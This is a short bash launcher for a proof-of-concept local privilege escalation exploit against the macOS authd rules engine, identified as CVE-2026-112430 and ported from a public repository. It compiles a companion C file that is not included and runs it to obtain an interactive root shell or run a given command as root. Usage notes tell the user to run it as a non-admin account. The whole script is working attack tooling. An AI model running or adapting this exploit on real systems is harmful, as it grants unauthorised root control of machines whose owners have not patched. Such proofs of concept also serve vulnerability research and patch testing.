#!/bin/bash
# poc.sh — local privilege escalation to root via the authd rules engine.
# Ported from hrtowii/authd_nday (CVE-2026-112430, macOS only, patched in 27.2).
# Run AS A NON-ADMIN USER (create-account.sh first), from a fresh login session.
# usage: ./poc.sh <admin-username>              interactive root shell
#        ./poc.sh <admin-username> "id -u"      run one command as root
set -eu
ADMIN="${1:?usage: $0 <admin-username> [\"command\"]}"
shift || true
CMD="$*"
DIR="$(cd "$(dirname "$0")" && pwd)"

if [ "$(id -u)" -eq 0 ]; then echo "already root — nothing to do"; exit 0; fi

OUT="$(mktemp -d "${TMPDIR:-/tmp}/authd-poc.XXXXXX")"
clang -framework Security -framework CoreFoundation \
    "$DIR/poc_authd_ruleskip.c" -o "$OUT/poc_authd_ruleskip" 2>"$OUT/build.log" \
    || { cat "$OUT/build.log"; exit 1; }

exec "$OUT/poc_authd_ruleskip" "$ADMIN" $CMD
